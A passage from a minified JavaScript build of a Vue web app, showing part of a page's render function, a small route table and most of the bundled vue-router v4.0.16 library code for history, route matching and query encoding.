                                    ? "text-red-500"
                                    : "text-green-500",
                                ]),
                              },
                              "error",
                              2,
                            ),
                            Jd,
                          ]))
                        : Pe("", !0),
                      e.counter > 0
                        ? (ee(), ue("div", Qd, kr(e.counter), 1))
                        : Pe("", !0),
                    ],
                  ),
                ]),
              ]),
            ]),
          ]))
        : Pe("", !0),
      e.automatic
        ? (ee(),
          ue("div", e9, [
            p("div", t9, [
              p("div", r9, [
                p("div", n9, [
                  p("div", o9, [
                    i9,
                    p(
                      "button",
                      {
                        onClick: t[12] || (t[12] = (a) => i.resetAutomatic()),
                        class: "bg-blue-600 rounded-xl",
                      },
                      a9,
                    ),
                  ]),
                ]),
                p(
                  "div",
                  {
                    class: "item-center mt-8 mb-4 rounded-lg",
                    onClick:
                      t[13] ||
                      (t[13] = (a) => {
                        (e.showModal = !0), i.resetAutomatic();
                      }),
                  },
                  [
                    p(
                      "div",
                      {
                        class: qe([
                          "flex w-full items-center justify-between rounded-lg border-1 border-solid bg-zinc-900 py-2 shadow-md",
                          e.failed ? "border-red-500" : "border-zinc-500",
                        ]),
                      },
                      [
                        p("div", l9, [
                          p("div", c9, [
                            p(
                              "p",
                              {
                                class: qe([
                                  "text-base",
                                  e.failed ? "text-red-600" : "text-green-600",
                                ]),
                              },
                              kr(
                                e.failed
                                  ? "Error Syncronizing"
                                  : "Initializing",
                              ),
                              3,
                            ),
                          ]),
                        ]),
                        p("div", f9, [
                          e.failed
                            ? (ee(), ue("button", h9, " Connect Manually "))
                            : Pe("", !0),
                        ]),
                      ],
                      2,
                    ),
                    p("div", u9, [
                      p("div", d9, [
                        p("div", p9, [p("span", g9, kr(e.app.appName), 1), m9]),
                      ]),
                      p("div", b9, [
                        p(
                          "img",
                          {
                            src: e.app.src,
                            alt: "",
                            class: "mx-1 w-12 rounded-full",
                          },
                          null,
                          8,
                          w9,
                        ),
                      ]),
                    ]),
                  ],
                ),
              ]),
            ]),
          ]))
        : Pe("", !0),
    ])
  );
}
var v9 = Xt(ed, [["render", y9]]);
const x9 = {},
  C9 = { class: "bg-white shadow" },
  _9 = p(
    "div",
    { class: "mx-auto max-w-7xl py-6 px-4 sm:px-6 lg:px-8" },
    [
      p(
        "h1",
        { class: "text-9xl my-72 font-bold leading-tight text-gray-900" },
        "Not Found",
      ),
    ],
    -1,
  ),
  L9 = [_9];
function k9(e, t) {
  return ee(), ue("header", C9, L9);
}
var E9 = Xt(x9, [["render", k9]]);
const A9 = [
  { path: "/", component: Wf, meta: { title: "Home" } },
  { path: "/registry", meta: { title: "Registry" }, component: v9 },
  { path: "/about", meta: { title: "About" }, component: oh },
  { path: "/:path(.*)", component: E9 },
];
/*!
 * vue-router v4.0.16
 * (c) 2022 Eduardo San Martin Morote
 * @license MIT
 */ const bc =
    typeof Symbol == "function" && typeof Symbol.toStringTag == "symbol",
  _r = (e) => (bc ? Symbol(e) : "_vr_" + e),
  I9 = _r("rvlm"),
  N1 = _r("rvd"),
  xs = _r("r"),
  wc = _r("rl"),
  ki = _r("rvl"),
  ir = typeof window != "undefined";
function S9(e) {
  return e.__esModule || (bc && e[Symbol.toStringTag] === "Module");
}
const ie = Object.assign;
function $o(e, t) {
  const r = {};
  for (const n in t) {
    const o = t[n];
    r[n] = Array.isArray(o) ? o.map(e) : e(o);
  }
  return r;
}
const Fr = () => {},
  T9 = /\/$/,
  M9 = (e) => e.replace(T9, "");
function zo(e, t, r = "/") {
  let n,
    o = {},
    i = "",
    a = "";
  const l = t.indexOf("?"),
    c = t.indexOf("#", l > -1 ? l : 0);
  return (
    l > -1 &&
      ((n = t.slice(0, l)),
      (i = t.slice(l + 1, c > -1 ? c : t.length)),
      (o = e(i))),
    c > -1 && ((n = n || t.slice(0, c)), (a = t.slice(c, t.length))),
    (n = P9(n != null ? n : t, r)),
    { fullPath: n + (i && "?") + i + a, path: n, query: o, hash: a }
  );
}
function N9(e, t) {
  const r = t.query ? e(t.query) : "";
  return t.path + (r && "?") + r + (t.hash || "");
}
function R1(e, t) {
  return !t || !e.toLowerCase().startsWith(t.toLowerCase())
    ? e
    : e.slice(t.length) || "/";
}
function R9(e, t, r) {
  const n = t.matched.length - 1,
    o = r.matched.length - 1;
  return (
    n > -1 &&
    n === o &&
    pr(t.matched[n], r.matched[o]) &&
    yc(t.params, r.params) &&
    e(t.query) === e(r.query) &&
    t.hash === r.hash
  );
}
function pr(e, t) {
  return (e.aliasOf || e) === (t.aliasOf || t);
}
function yc(e, t) {
  if (Object.keys(e).length !== Object.keys(t).length) return !1;
  for (const r in e) if (!j9(e[r], t[r])) return !1;
  return !0;
}
function j9(e, t) {
  return Array.isArray(e) ? j1(e, t) : Array.isArray(t) ? j1(t, e) : e === t;
}
function j1(e, t) {
  return Array.isArray(t)
    ? e.length === t.length && e.every((r, n) => r === t[n])
    : e.length === 1 && e[0] === t;
}
function P9(e, t) {
  if (e.startsWith("/")) return e;
  if (!e) return t;
  const r = t.split("/"),
    n = e.split("/");
  let o = r.length - 1,
    i,
    a;
  for (i = 0; i < n.length; i++)
    if (((a = n[i]), !(o === 1 || a === ".")))
      if (a === "..") o--;
      else break;
  return (
    r.slice(0, o).join("/") +
    "/" +
    n.slice(i - (i === n.length ? 1 : 0)).join("/")
  );
}
var tn;
(function (e) {
  (e.pop = "pop"), (e.push = "push");
})(tn || (tn = {}));
var Hr;
(function (e) {
  (e.back = "back"), (e.forward = "forward"), (e.unknown = "");
})(Hr || (Hr = {}));
function O9(e) {
  if (!e)
    if (ir) {
      const t = document.querySelector("base");
      (e = (t && t.getAttribute("href")) || "/"),
        (e = e.replace(/^\w+:\/\/[^\/]+/, ""));
    } else e = "/";
  return e[0] !== "/" && e[0] !== "#" && (e = "/" + e), M9(e);
}
const D9 = /^[^#]+#/;
function B9(e, t) {
  return e.replace(D9, "#") + t;
}
function F9(e, t) {
  const r = document.documentElement.getBoundingClientRect(),
    n = e.getBoundingClientRect();
  return {
    behavior: t.behavior,
    left: n.left - r.left - (t.left || 0),
    top: n.top - r.top - (t.top || 0),
  };
}
const Co = () => ({ left: window.pageXOffset, top: window.pageYOffset });
function H9(e) {
  let t;
  if ("el" in e) {
    const r = e.el,
      n = typeof r == "string" && r.startsWith("#"),
      o =
        typeof r == "string"
          ? n
            ? document.getElementById(r.slice(1))
            : document.querySelector(r)
          : r;
    if (!o) return;
    t = F9(o, e);
  } else t = e;
  "scrollBehavior" in document.documentElement.style
    ? window.scrollTo(t)
    : window.scrollTo(
        t.left != null ? t.left : window.pageXOffset,
        t.top != null ? t.top : window.pageYOffset,
      );
}
function P1(e, t) {
  return (history.state ? history.state.position - t : -1) + e;
}
const Ei = new Map();
function $9(e, t) {
  Ei.set(e, t);
}
function z9(e) {
  const t = Ei.get(e);
  return Ei.delete(e), t;
}
let U9 = () => location.protocol + "//" + location.host;
function vc(e, t) {
  const { pathname: r, search: n, hash: o } = t,
    i = e.indexOf("#");
  if (i > -1) {
    let l = o.includes(e.slice(i)) ? e.slice(i).length : 1,
      c = o.slice(l);
    return c[0] !== "/" && (c = "/" + c), R1(c, "");
  }
  return R1(r, e) + n + o;
}
function V9(e, t, r, n) {
  let o = [],
    i = [],
    a = null;
  const l = ({ state: m }) => {
    const x = vc(e, location),
      A = r.value,
      j = t.value;
    let M = 0;
    if (m) {
      if (((r.value = x), (t.value = m), a && a === A)) {
        a = null;
        return;
      }
      M = j ? m.position - j.position : 0;
    } else n(x);
    o.forEach((T) => {
      T(r.value, A, {
        delta: M,
        type: tn.pop,
        direction: M ? (M > 0 ? Hr.forward : Hr.back) : Hr.unknown,
      });
    });
  };
  function c() {
    a = r.value;
  }
  function f(m) {
    o.push(m);
    const x = () => {
      const A = o.indexOf(m);
      A > -1 && o.splice(A, 1);
    };
    return i.push(x), x;
  }
  function u() {
    const { history: m } = window;
    !m.state || m.replaceState(ie({}, m.state, { scroll: Co() }), "");
  }
  function g() {
    for (const m of i) m();
    (i = []),
      window.removeEventListener("popstate", l),
      window.removeEventListener("beforeunload", u);
  }
  return (
    window.addEventListener("popstate", l),
    window.addEventListener("beforeunload", u),
    { pauseListeners: c, listen: f, destroy: g }
  );
}
function O1(e, t, r, n = !1, o = !1) {
  return {
    back: e,
    current: t,
    forward: r,
    replaced: n,
    position: window.history.length,
    scroll: o ? Co() : null,
  };
}
function W9(e) {
  const { history: t, location: r } = window,
    n = { value: vc(e, r) },
    o = { value: t.state };
  o.value ||
    i(
      n.value,
      {
        back: null,
        current: n.value,
        forward: null,
        position: t.length - 1,
        replaced: !0,
        scroll: null,
      },
      !0,
    );
  function i(c, f, u) {
    const g = e.indexOf("#"),
      m =
        g > -1
          ? (r.host && document.querySelector("base") ? e : e.slice(g)) + c
          : U9() + e + c;
    try {
      t[u ? "replaceState" : "pushState"](f, "", m), (o.value = f);
    } catch (x) {
      console.error(x), r[u ? "replace" : "assign"](m);
    }
  }
  function a(c, f) {
    const u = ie({}, t.state, O1(o.value.back, c, o.value.forward, !0), f, {
      position: o.value.position,
    });
    i(c, u, !0), (n.value = c);
  }
  function l(c, f) {
    const u = ie({}, o.value, t.state, { forward: c, scroll: Co() });
    i(u.current, u, !0);
    const g = ie({}, O1(n.value, c, null), { position: u.position + 1 }, f);
    i(c, g, !1), (n.value = c);
  }
  return { location: n, state: o, push: l, replace: a };
}
function K9(e) {
  e = O9(e);
  const t = W9(e),
    r = V9(e, t.state, t.location, t.replace);
  function n(i, a = !0) {
    a || r.pauseListeners(), history.go(i);
  }
  const o = ie(
    { location: "", base: e, go: n, createHref: B9.bind(null, e) },
    t,
    r,
  );
  return (
    Object.defineProperty(o, "location", {
      enumerable: !0,
      get: () => t.location.value,
    }),
    Object.defineProperty(o, "state", {
      enumerable: !0,
      get: () => t.state.value,
    }),
    o
  );
}
function Z9(e) {
  return typeof e == "string" || (e && typeof e == "object");
}
function xc(e) {
  return typeof e == "string" || typeof e == "symbol";
}
const kt = {
    path: "/",
    name: void 0,
    params: {},
    query: {},
    hash: "",
    fullPath: "/",
    matched: [],
    meta: {},
    redirectedFrom: void 0,
  },
  Cc = _r("nf");
var D1;
(function (e) {
  (e[(e.aborted = 4)] = "aborted"),
    (e[(e.cancelled = 8)] = "cancelled"),
    (e[(e.duplicated = 16)] = "duplicated");
})(D1 || (D1 = {}));
function gr(e, t) {
  return ie(new Error(), { type: e, [Cc]: !0 }, t);
}
function Et(e, t) {
  return e instanceof Error && Cc in e && (t == null || !!(e.type & t));
}
const B1 = "[^/]+?",
  q9 = { sensitive: !1, strict: !1, start: !0, end: !0 },
  G9 = /[.+*?^${}()[\]/\\]/g;
function X9(e, t) {
  const r = ie({}, q9, t),
    n = [];
  let o = r.start ? "^" : "";
  const i = [];
  for (const f of e) {
    const u = f.length ? [] : [90];
    r.strict && !f.length && (o += "/");
    for (let g = 0; g < f.length; g++) {
      const m = f[g];
      let x = 40 + (r.sensitive ? 0.25 : 0);
      if (m.type === 0)
        g || (o += "/"), (o += m.value.replace(G9, "\\$&")), (x += 40);
      else if (m.type === 1) {
        const { value: A, repeatable: j, optional: M, regexp: T } = m;
        i.push({ name: A, repeatable: j, optional: M });
        const $ = T || B1;
        if ($ !== B1) {
          x += 10;
          try {
            new RegExp(`(${$})`);
          } catch (X) {
            throw new Error(
              `Invalid custom RegExp for param "${A}" (${$}): ` + X.message,
            );
          }
        }
        let K = j ? `((?:${$})(?:/(?:${$}))*)` : `(${$})`;
        g || (K = M && f.length < 2 ? `(?:/${K})` : "/" + K),
          M && (K += "?"),
          (o += K),
          (x += 20),
          M && (x += -8),
          j && (x += -20),
          $ === ".*" && (x += -50);
      }
      u.push(x);
    }
    n.push(u);
  }
  if (r.strict && r.end) {
    const f = n.length - 1;
    n[f][n[f].length - 1] += 0.7000000000000001;
  }
  r.strict || (o += "/?"), r.end ? (o += "$") : r.strict && (o += "(?:/|$)");
  const a = new RegExp(o, r.sensitive ? "" : "i");
  function l(f) {
    const u = f.match(a),
      g = {};
    if (!u) return null;
    for (let m = 1; m < u.length; m++) {
      const x = u[m] || "",
        A = i[m - 1];
      g[A.name] = x && A.repeatable ? x.split("/") : x;
    }
    return g;
  }
  function c(f) {
    let u = "",
      g = !1;
    for (const m of e) {
      (!g || !u.endsWith("/")) && (u += "/"), (g = !1);
      for (const x of m)
        if (x.type === 0) u += x.value;
        else if (x.type === 1) {
          const { value: A, repeatable: j, optional: M } = x,
            T = A in f ? f[A] : "";
          if (Array.isArray(T) && !j)
            throw new Error(
              `Provided param "${A}" is an array but it is not repeatable (* or + modifiers)`,
            );
          const $ = Array.isArray(T) ? T.join("/") : T;
          if (!$)
            if (M)
              m.length < 2 &&
                e.length > 1 &&
                (u.endsWith("/") ? (u = u.slice(0, -1)) : (g = !0));
            else throw new Error(`Missing required param "${A}"`);
          u += $;
        }
    }
    return u;
  }
  return { re: a, score: n, keys: i, parse: l, stringify: c };
}
function Y9(e, t) {
  let r = 0;
  for (; r < e.length && r < t.length; ) {
    const n = t[r] - e[r];
    if (n) return n;
    r++;
  }
  return e.length < t.length
    ? e.length === 1 && e[0] === 40 + 40
      ? -1
      : 1
    : e.length > t.length
      ? t.length === 1 && t[0] === 40 + 40
        ? 1
        : -1
      : 0;
}
function J9(e, t) {
  let r = 0;
  const n = e.score,
    o = t.score;
  for (; r < n.length && r < o.length; ) {
    const i = Y9(n[r], o[r]);
    if (i) return i;
    r++;
  }
  if (Math.abs(o.length - n.length) === 1) {
    if (F1(n)) return 1;
    if (F1(o)) return -1;
  }
  return o.length - n.length;
}
function F1(e) {
  const t = e[e.length - 1];
  return e.length > 0 && t[t.length - 1] < 0;
}
const Q9 = { type: 0, value: "" },
  ep = /[a-zA-Z0-9_]/;
function tp(e) {
  if (!e) return [[]];
  if (e === "/") return [[Q9]];
  if (!e.startsWith("/")) throw new Error(`Invalid path "${e}"`);
  function t(x) {
    throw new Error(`ERR (${r})/"${f}": ${x}`);
  }
  let r = 0,
    n = r;
  const o = [];
  let i;
  function a() {
    i && o.push(i), (i = []);
  }
  let l = 0,
    c,
    f = "",
    u = "";
  function g() {
    !f ||
      (r === 0
        ? i.push({ type: 0, value: f })
        : r === 1 || r === 2 || r === 3
          ? (i.length > 1 &&
              (c === "*" || c === "+") &&
              t(
                `A repeatable param (${f}) must be alone in its segment. eg: '/:ids+.`,
              ),
            i.push({
              type: 1,
              value: f,
              regexp: u,
              repeatable: c === "*" || c === "+",
              optional: c === "*" || c === "?",
            }))
          : t("Invalid state to consume buffer"),
      (f = ""));
  }
  function m() {
    f += c;
  }
  for (; l < e.length; ) {
    if (((c = e[l++]), c === "\\" && r !== 2)) {
      (n = r), (r = 4);
      continue;
    }
    switch (r) {
      case 0:
        c === "/" ? (f && g(), a()) : c === ":" ? (g(), (r = 1)) : m();
        break;
      case 4:
        m(), (r = n);
        break;
      case 1:
        c === "("
          ? (r = 2)
          : ep.test(c)
            ? m()
            : (g(), (r = 0), c !== "*" && c !== "?" && c !== "+" && l--);
        break;
      case 2:
        c === ")"
          ? u[u.length - 1] == "\\"
            ? (u = u.slice(0, -1) + c)
            : (r = 3)
          : (u += c);
        break;
      case 3:
        g(), (r = 0), c !== "*" && c !== "?" && c !== "+" && l--, (u = "");
        break;
      default:
        t("Unknown state");
        break;
    }
  }
  return r === 2 && t(`Unfinished custom RegExp for param "${f}"`), g(), a(), o;
}
function rp(e, t, r) {
  const n = X9(tp(e.path), r),
    o = ie(n, { record: e, parent: t, children: [], alias: [] });
  return t && !o.record.aliasOf == !t.record.aliasOf && t.children.push(o), o;
}
function np(e, t) {
  const r = [],
    n = new Map();
  t = $1({ strict: !1, end: !0, sensitive: !1 }, t);
  function o(u) {
    return n.get(u);
  }
  function i(u, g, m) {
    const x = !m,
      A = ip(u);
    A.aliasOf = m && m.record;
    const j = $1(t, u),
      M = [A];
    if ("alias" in u) {
      const K = typeof u.alias == "string" ? [u.alias] : u.alias;
      for (const X of K)
        M.push(
          ie({}, A, {
            components: m ? m.record.components : A.components,
            path: X,
            aliasOf: m ? m.record : A,
          }),
        );
    }
    let T, $;
    for (const K of M) {
      const { path: X } = K;
      if (g && X[0] !== "/") {
        const ge = g.record.path,
          Ie = ge[ge.length - 1] === "/" ? "" : "/";
        K.path = g.record.path + (X && Ie + X);
      }
      if (
        ((T = rp(K, g, j)),
        m
          ? m.alias.push(T)
          : (($ = $ || T),
            $ !== T && $.alias.push(T),
            x && u.name && !H1(T) && a(u.name)),
        "children" in A)
      ) {
        const ge = A.children;
        for (let Ie = 0; Ie < ge.length; Ie++)
          i(ge[Ie], T, m && m.children[Ie]);
      }
      (m = m || T), c(T);
    }
    return $
      ? () => {
          a($);
        }
      : Fr;
  }
  function a(u) {
    if (xc(u)) {
      const g = n.get(u);
      g &&
        (n.delete(u),
        r.splice(r.indexOf(g), 1),
        g.children.forEach(a),
        g.alias.forEach(a));
    } else {
      const g = r.indexOf(u);
      g > -1 &&
        (r.splice(g, 1),
        u.record.name && n.delete(u.record.name),
        u.children.forEach(a),
        u.alias.forEach(a));
    }
  }
  function l() {
    return r;
  }
  function c(u) {
    let g = 0;
    for (
      ;
      g < r.length &&
      J9(u, r[g]) >= 0 &&
      (u.record.path !== r[g].record.path || !_c(u, r[g]));

    )
      g++;
    r.splice(g, 0, u), u.record.name && !H1(u) && n.set(u.record.name, u);
  }
  function f(u, g) {
    let m,
      x = {},
      A,
      j;
    if ("name" in u && u.name) {
      if (((m = n.get(u.name)), !m)) throw gr(1, { location: u });
      (j = m.record.name),
        (x = ie(
          op(
            g.params,
            m.keys.filter(($) => !$.optional).map(($) => $.name),
          ),
          u.params,
        )),
        (A = m.stringify(x));
    } else if ("path" in u)
      (A = u.path),
        (m = r.find(($) => $.re.test(A))),
        m && ((x = m.parse(A)), (j = m.record.name));
    else {
      if (((m = g.name ? n.get(g.name) : r.find(($) => $.re.test(g.path))), !m))
        throw gr(1, { location: u, currentLocation: g });
      (j = m.record.name),
        (x = ie({}, g.params, u.params)),
        (A = m.stringify(x));
    }
    const M = [];
    let T = m;
    for (; T; ) M.unshift(T.record), (T = T.parent);
    return { name: j, path: A, params: x, matched: M, meta: ap(M) };
  }
  return (
    e.forEach((u) => i(u)),
    {
      addRoute: i,
      resolve: f,
      removeRoute: a,
      getRoutes: l,
      getRecordMatcher: o,
    }
  );
}
function op(e, t) {
  const r = {};
  for (const n of t) n in e && (r[n] = e[n]);
  return r;
}
function ip(e) {
  return {
    path: e.path,
    redirect: e.redirect,
    name: e.name,
    meta: e.meta || {},
    aliasOf: void 0,
    beforeEnter: e.beforeEnter,
    props: sp(e),
    children: e.children || [],
    instances: {},
    leaveGuards: new Set(),
    updateGuards: new Set(),
    enterCallbacks: {},
    components:
      "components" in e ? e.components || {} : { default: e.component },
  };
}
function sp(e) {
  const t = {},
    r = e.props || !1;
  if ("component" in e) t.default = r;
  else for (const n in e.components) t[n] = typeof r == "boolean" ? r : r[n];
  return t;
}
function H1(e) {
  for (; e; ) {
    if (e.record.aliasOf) return !0;
    e = e.parent;
  }
  return !1;
}
function ap(e) {
  return e.reduce((t, r) => ie(t, r.meta), {});
}
function $1(e, t) {
  const r = {};
  for (const n in e) r[n] = n in t ? t[n] : e[n];
  return r;
}
function _c(e, t) {
  return t.children.some((r) => r === e || _c(e, r));
}
const Lc = /#/g,
  lp = /&/g,
  cp = /\//g,
  fp = /=/g,
  hp = /\?/g,
  kc = /\+/g,
  up = /%5B/g,
  dp = /%5D/g,
  Ec = /%5E/g,
  pp = /%60/g,
  Ac = /%7B/g,
  gp = /%7C/g,
  Ic = /%7D/g,
  mp = /%20/g;
function Cs(e) {
  return encodeURI("" + e)
    .replace(gp, "|")
    .replace(up, "[")
    .replace(dp, "]");
}
function bp(e) {
  return Cs(e).replace(Ac, "{").replace(Ic, "}").replace(Ec, "^");
}
function Ai(e) {
  return Cs(e)
    .replace(kc, "%2B")
    .replace(mp, "+")
    .replace(Lc, "%23")
    .replace(lp, "%26")
    .replace(pp, "`")
    .replace(Ac, "{")
    .replace(Ic, "}")
    .replace(Ec, "^");
}
function wp(e) {
  return Ai(e).replace(fp, "%3D");
}
function yp(e) {
  return Cs(e).replace(Lc, "%23").replace(hp, "%3F");
}
function vp(e) {
  return e == null ? "" : yp(e).replace(cp, "%2F");
}
function Kn(e) {
  try {
    return decodeURIComponent("" + e);
  } catch {}
  return "" + e;
}
function xp(e) {
  const t = {};
  if (e === "" || e === "?") return t;
  const n = (e[0] === "?" ? e.slice(1) : e).split("&");
  for (let o = 0; o < n.length; ++o) {
    const i = n[o].replace(kc, " "),
      a = i.indexOf("="),
      l = Kn(a < 0 ? i : i.slice(0, a)),
      c = a < 0 ? null : Kn(i.slice(a + 1));
    if (l in t) {
      let f = t[l];
      Array.isArray(f) || (f = t[l] = [f]), f.push(c);
    } else t[l] = c;
  }
  return t;
}
function z1(e) {
  let t = "";
  for (let r in e) {
    const n = e[r];
    if (((r = wp(r)), n == null)) {
      n !== void 0 && (t += (t.length ? "&" : "") + r);
      continue;
    }
    (Array.isArray(n) ? n.map((i) => i && Ai(i)) : [n && Ai(n)]).forEach(
      (i) => {
        i !== void 0 &&
          ((t += (t.length ? "&" : "") + r), i != null && (t += "=" + i));
      },
    );
  }
  return t;
}
function Cp(e) {
  const t = {};
  for (const r in e) {
    const n = e[r];
    n !== void 0 &&
      (t[r] = Array.isArray(n)
        ? n.map((o) => (o == null ? null : "" + o))
        : n == null
          ? n
          : "" + n);
  }
  return t;
}
function Ir() {
  let e = [];
  function t(n) {
    return (
      e.push(n),
      () => {
        const o = e.indexOf(n);
        o > -1 && e.splice(o, 1);
      }
    );
  }
  function r() {
    e = [];
  }
  return { add: t, list: () => e, reset: r };
}
function St(e, t, r, n, o) {
  const i = n && (n.enterCallbacks[o] = n.enterCallbacks[o] || []);
  return () =>
    new Promise((a, l) => {
      const c = (g) => {
          g === !1
            ? l(gr(4, { from: r, to: t }))
            : g instanceof Error
              ? l(g)
              : Z9(g)
                ? l(gr(2, { from: t, to: g }))
                : (i &&
                    n.enterCallbacks[o] === i &&
                    typeof g == "function" &&
                    i.push(g),
                  a());
        },
        f = e.call(n && n.instances[o], t, r, c);
      let u = Promise.resolve(f);
      e.length < 3 && (u = u.then(c)), u.catch((g) => l(g));
    });
}
function Uo(e, t, r, n) {
  const o = [];
  for (const i of e)
    for (const a in i.components) {
      let l = i.components[a];
      if (!(t !== "beforeRouteEnter" && !i.instances[a]))
        if (_p(l)) {
          const f = (l.__vccOpts || l)[t];
          f && o.push(St(f, r, n, i, a));
        } else {
          let c = l();
          o.push(() =>
            c.then((f) => {
              if (!f)
                return Promise.reject(
                  new Error(`Couldn't resolve component "${a}" at "${i.path}"`),
                );
              const u = S9(f) ? f.default : f;
              i.components[a] = u;
              const m = (u.__vccOpts || u)[t];
              return m && St(m, r, n, i, a)();
            }),
          );
        }
    }
  return o;
}
function _p(e) {
  return (
    typeof e == "object" ||
    "displayName" in e ||
    "props" in e ||
    "__vccOpts" in e
  );
}
function U1(e) {
  const t = Nt(xs),
    r = Nt(wc),
    n = ct(() => t.resolve(Rr(e.to))),
    o = ct(() => {
      const { matched: c } = n.value,
        { length: f } = c,
        u = c[f - 1],
        g = r.matched;
      if (!u || !g.length) return -1;
      const m = g.findIndex(pr.bind(null, u));
      if (m > -1) return m;
      const x = V1(c[f - 2]);
      return f > 1 && V1(u) === x && g[g.length - 1].path !== x
        ? g.findIndex(pr.bind(null, c[f - 2]))
        : m;
    }),
    i = ct(() => o.value > -1 && Ap(r.params, n.value.params)),
    a = ct(
      () =>
        o.value > -1 &&
        o.value === r.matched.length - 1 &&
        yc(r.params, n.value.params),
    );
  function l(c = {}) {
    return Ep(c)
      ? t[Rr(e.replace) ? "replace" : "push"](Rr(e.to)).catch(Fr)
      : Promise.resolve();
  }
  return {
    route: n,
    href: ct(() => n.value.href),
    isActive: i,
    isExactActive: a,
    navigate: l,
  };
}
const Lp = Ta({
    name: "RouterLink",
    compatConfig: { MODE: 3 },
    props: {
      to: { type: [String, Object], required: !0 },
      replace: Boolean,
      activeClass: String,
      exactActiveClass: String,
      custom: Boolean,
      ariaCurrentValue: { type: String, default: "page" },
    },
    useLink: U1,
    setup(e, { slots: t }) {
      const r = rn(U1(e)),
        { options: n } = Nt(xs),
        o = ct(() => ({
          [W1(e.activeClass, n.linkActiveClass, "router-link-active")]:
            r.isActive,
          [W1(
            e.exactActiveClass,
            n.linkExactActiveClass,
            "router-link-exact-active",
          )]: r.isExactActive,
        }));
      return () => {
        const i = t.default && t.default(r);
        return e.custom
          ? i
          : Xa(
              "a",
              {
                "aria-current": r.isExactActive ? e.ariaCurrentValue : null,
                href: r.href,
                onClick: r.navigate,
                class: o.value,
              },
              i,
            );
      };
    },
  }),
  kp = Lp;
function Ep(e) {
  if (
    !(e.metaKey || e.altKey || e.ctrlKey || e.shiftKey) &&
    !e.defaultPrevented &&
    !(e.button !== void 0 && e.button !== 0)
  ) {
    if (e.currentTarget && e.currentTarget.getAttribute) {
      const t = e.currentTarget.getAttribute("target");
      if (/\b_blank\b/i.test(t)) return;
    }
    return e.preventDefault && e.preventDefault(), !0;
  }
}
function Ap(e, t) {
  for (const r in t) {
    const n = t[r],
      o = e[r];
    if (typeof n == "string") {
      if (n !== o) return !1;
    } else if (
      !Array.isArray(o) ||
      o.length !== n.length ||
      n.some((i, a) => i !== o[a])
    )
      return !1;
  }
  return !0;
}
function V1(e) {
  return e ? (e.aliasOf ? e.aliasOf.path : e.path) : "";
}
const W1 = (e, t, r) => (e != null ? e : t != null ? t : r),
  Ip = Ta({
    name: "RouterView",
    inheritAttrs: !1,
    props: { name: { type: String, default: "default" }, route: Object },
    compatConfig: { MODE: 3 },
    setup(e, { attrs: t, slots: r }) {
      const n = Nt(ki),
        o = ct(() => e.route || n.value),
        i = Nt(N1, 0),
        a = ct(() => o.value.matched[i]);
      Ln(N1, i + 1), Ln(I9, a), Ln(ki, o);
      const l = C0();
      return (
        kn(
          () => [l.value, a.value, e.name],
          ([c, f, u], [g, m, x]) => {
            f &&
              ((f.instances[u] = c),
              m &&
                m !== f &&
                c &&
                c === g &&
                (f.leaveGuards.size || (f.leaveGuards = m.leaveGuards),
                f.updateGuards.size || (f.updateGuards = m.updateGuards))),
              c &&
                f &&
                (!m || !pr(f, m) || !g) &&
                (f.enterCallbacks[u] || []).forEach((A) => A(c));
          },
          { flush: "post" },
        ),
        () => {
          const c = o.value,
            f = a.value,
            u = f && f.components[e.name],
            g = e.name;
          if (!u) return K1(r.default, { Component: u, route: c });
          const m = f.props[e.name],
            x = m
              ? m === !0
                ? c.params
                : typeof m == "function"
                  ? m(c)
                  : m
              : null,
            j = Xa(
              u,
              ie({}, x, t, {
                onVnodeUnmounted: (M) => {
                  M.component.isUnmounted && (f.instances[g] = null);
                },
                ref: l,
              }),
            );
          return K1(r.default, { Component: j, route: c }) || j;
        }
      );
    },
  });
function K1(e, t) {
  if (!e) return null;
  const r = e(t);
  return r.length === 1 ? r[0] : r;
}
const Sp = Ip;
function Tp(e) {
  const t = np(e.routes, e),
    r = e.parseQuery || xp,
    n = e.stringifyQuery || z1,
    o = e.history,
    i = Ir(),
    a = Ir(),
    l = Ir(),
    c = _0(kt);
  let f = kt;
  ir &&
    e.scrollBehavior &&
    "scrollRestoration" in history &&
    (history.scrollRestoration = "manual");
  const u = $o.bind(null, (w) => "" + w),
    g = $o.bind(null, vp),
    m = $o.bind(null, Kn);
  function x(w, R) {
    let E, P;
    return (
      xc(w) ? ((E = t.getRecordMatcher(w)), (P = R)) : (P = w), t.addRoute(P, E)
    );
  }
  function A(w) {
    const R = t.getRecordMatcher(w);
    R && t.removeRoute(R);
  }
  function j() {
    return t.getRoutes().map((w) => w.record);
  }
  function M(w) {
    return !!t.getRecordMatcher(w);
  }
  function T(w, R) {
    if (((R = ie({}, R || c.value)), typeof w == "string")) {
      const U = zo(r, w, R.path),
        h = t.resolve({ path: U.path }, R),
        d = o.createHref(U.fullPath);
      return ie(U, h, {
        params: m(h.params),
        hash: Kn(U.hash),
        redirectedFrom: void 0,
        href: d,
      });
    }
    let E;
    if ("path" in w) E = ie({}, w, { path: zo(r, w.path, R.path).path });
    else {
      const U = ie({}, w.params);
      for (const h in U) U[h] == null && delete U[h];
      (E = ie({}, w, { params: g(w.params) })), (R.params = g(R.params));
    }
    const P = t.resolve(E, R),
      re = w.hash || "";
    P.params = u(m(P.params));
    const ce = N9(n, ie({}, w, { hash: bp(re), path: P.path })),
      V = o.createHref(ce);
    return ie(
      { fullPath: ce, hash: re, query: n === z1 ? Cp(w.query) : w.query || {} },
      P,
      { redirectedFrom: void 0, href: V },
    );
  }
  function $(w) {
    return typeof w == "string" ? zo(r, w, c.value.path) : ie({}, w);
  }
  function K(w, R) {
    if (f !== w) return gr(8, { from: R, to: w });
  }
  function X(w) {
    return He(w);
  }
  function ge(w) {
    return X(ie($(w), { replace: !0 }));
  }
  function Ie(w) {
    const R = w.matched[w.matched.length - 1];
    if (R && R.redirect) {
      const { redirect: E } = R;
      let P = typeof E == "function" ? E(w) : E;
      return (
        typeof P == "string" &&
          ((P = P.includes("?") || P.includes("#") ? (P = $(P)) : { path: P }),
          (P.params = {})),
        ie({ query: w.query, hash: w.hash, params: w.params }, P)
      );
    }
  }
  function He(w, R) {
    const E = (f = T(w)),
      P = c.value,
      re = w.state,
      ce = w.force,
      V = w.replace === !0,
      U = Ie(E);
    if (U) return He(ie($(U), { state: re, force: ce, replace: V }), R || E);
    const h = E;
    h.redirectedFrom = R;
    let d;
    return (
      !ce &&
        R9(n, P, E) &&
        ((d = gr(16, { to: h, from: P })), Jt(P, P, !0, !1)),
      (d ? Promise.resolve(d) : fe(h, P))
        .catch((b) => (Et(b) ? (Et(b, 2) ? b : $e(b)) : le(b, h, P)))
